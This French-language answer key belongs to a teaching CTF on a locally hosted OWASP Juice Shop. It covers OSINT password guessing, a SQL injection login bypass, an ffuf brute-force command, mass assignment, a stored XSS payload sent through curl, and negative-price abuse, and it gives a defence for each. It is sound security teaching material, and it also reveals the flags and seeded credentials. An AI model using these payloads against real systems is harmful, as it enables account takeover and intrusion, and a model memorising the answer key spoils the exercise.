# Corrige - CTF "Operation SocialBox" (TP4 + TP5)

*Document correcteur - NE PAS distribuer aux etudiants.*

On note le nombre de drapeaux captures. Pas de bareme par question. Grille indicative :
Niveaux 1-2 = recon + acces initial, Niveau 3 = elevation, Niveau 4 = controle d'acces,
Niveau 5 = abus des droits admin (plus difficile).

## Niveau 1 - Reconnaissance (SocialBox)

Deux drapeaux et deux renseignements. Rien n'est donne en clair.

- **Drapeau "source" (encode).** Dans un commentaire HTML en haut du `<body>`, une note
  "config interne" contient une chaine base64 :
  `RkxBR3tTMEMxQUxCMFhfVjEzV19TMFVSQzN9`. Decodee (`base64 -d`) :
  `FLAG{S0C1ALB0X_V13W_S0URC3}`. Lecon : ce qui part dans le navigateur est lisible ;
  le base64 n'est pas du chiffrement.
- **Drapeau "brouillon".** Bloc `.card` en `style="display:none"` (`id="brouillon-4471"`),
  trouvable via DevTools ou en cherchant "FLAG" dans la source :
  `FLAG{BR0U1LL0N_PR1V3}`. Cacher n'est pas proteger.

- **E-mail professionnel de Paul.** Il n'est pas affiche directement. La convention se
  deduit du commentaire de la collegue **Sophie Dubois** : `sophie.dubois@juice-sh.op`
  => format `prenom.nom@juice-sh.op`. Applique a Paul Michel :
  **`paul.michel@juice-sh.op`**.

- **Mot de passe de Paul.** A reconstituer en croisant plusieurs elements :
  - le nom de son chien, **Caramel** (post du 2 mars + post du 28 janvier) ;
  - son habitude : il garde "Caramel" dans ses mots de passe "depuis gamin"
    (post du 28 janvier) ;
  - son annee de naissance : le pseudo **paulm98** (sous le nom, dans "A propos", et
    dans le brouillon qui precise que "l'annee est de trop") pointe sur **98**, corrobore
    par le "throwback promo 2016 de rhetho, presque 10 ans" => naissance vers **1998**.
  - Construction attendue (nom + annee, sans separateur, initiale majuscule) :
    **`Caramel1998`**. C'est exactement le mot de passe seede pour son compte.

## Niveau 2 - Acces initial

- Connexion sur la boutique avec `paul.michel@juice-sh.op` / `Caramel1998`
  (compte seede, voir README). Preuve : session ouverte au nom de Paul Michel.
- Adresse enregistree sur son compte (page `/#/address` ou `GET /api/Addresss` avec son
  jeton) : **Rue Paradis 42, 4000 Liege, Belgique**. C'est l'impact de la prise de compte.

## Niveau 3 - Elevation (acces admin)

Deux chemins acceptes (flag code "Login Admin") :

- **SQLi login bypass.** Email = `' OR 1=1--` (ou visant le premier compte, l'admin). La
  saisie est concatenee dans la requete => condition toujours vraie, mot de passe ignore.
  Defense : requete parametree + compte BDD a droits minimaux.
- **Brute force.** Cible `admin@juice-sh.op`, mot de passe faible, aucun rate limiting :
  ```bash
  ffuf -w /usr/share/wordlists/rockyou.txt -X POST \
    -u http://127.0.0.1:3001/rest/user/login \
    -H 'Content-Type: application/json' \
    -d '{"email":"admin@juice-sh.op","password":"FUZZ"}' \
    -mc 200 -fr 'Invalid email or password'
  ```
  La tentative qui renvoie 200 donne le mot de passe. Defense : politique de mot de
  passe, rate limiting, MFA, pas de compte par defaut.

## Niveau 4 - Controle d'acces

- **Mass assignment.** `POST /api/Users` : ajouter `"role":"admin"` dans le JSON
  d'inscription. Defense : liste blanche des champs acceptes ; `role` fixe cote serveur.
- **Total negatif.** `POST /api/BasketItems` intercepte -> quantite `-100` ; commande a
  total negatif. Defense : valider la regle metier cote serveur (quantite > 0, total >= 0).

## Niveau 5 - Abus des droits admin (produits)

Prerequis : jeton administrateur (Niveau 3). Recuperer le jeton admin dans la requete de
login (Burp), puis l'utiliser dans l'en-tete `Authorization: Bearer <jeton>`.

- **Produit piege (API-only XSS).** En admin, creer un produit via l'API avec une charge
  dans le nom, sans passer par le formulaire (qui filtrerait) :
  ```bash
  curl -X POST http://127.0.0.1:3001/api/Products \
    -H 'Content-Type: application/json' -H 'Authorization: Bearer <JETON_ADMIN>' \
    --data-binary '{"name":"<iframe src=\"javascript:alert(`xss`)\">","price":1,"description":"promo"}'
  ```
  La fiche du produit execute alors le code chez tout visiteur. Defi "API-only XSS".
  Defense : encodage en sortie + validation/sanitisation cote serveur (ne pas se fier au
  filtrage du frontend, contournable via l'API).

- **Produit au prix negatif.** Meme endpoint, avec un prix negatif :
  ```bash
  curl -X POST http://127.0.0.1:3001/api/Products \
    -H 'Content-Type: application/json' -H 'Authorization: Bearer <JETON_ADMIN>' \
    --data-binary '{"name":"Lot defectueux","price":-50,"description":"erreur de saisie"}'
  ```
  L'API accepte un prix < 0 faute de validation metier. Preuve : produit cree avec un prix
  negatif. Defense : contrainte cote serveur (price >= 0), regle metier validee a l'ecriture.

---

### Drapeaux SocialBox (reference)
base64 -> `FLAG{S0C1ALB0X_V13W_S0URC3}` (commentaire) et `FLAG{BR0U1LL0N_PR1V3}`
(brouillon cache). Les autres drapeaux sont les flag codes generes par Juice Shop en
mode `ctf`.

### Identifiants reconstitues (reference)
`paul.michel@juice-sh.op` / `Caramel1998`. Le compte est cree automatiquement au
demarrage par le service `seed-paul` (inscription via l'API de Juice Shop, voir README).
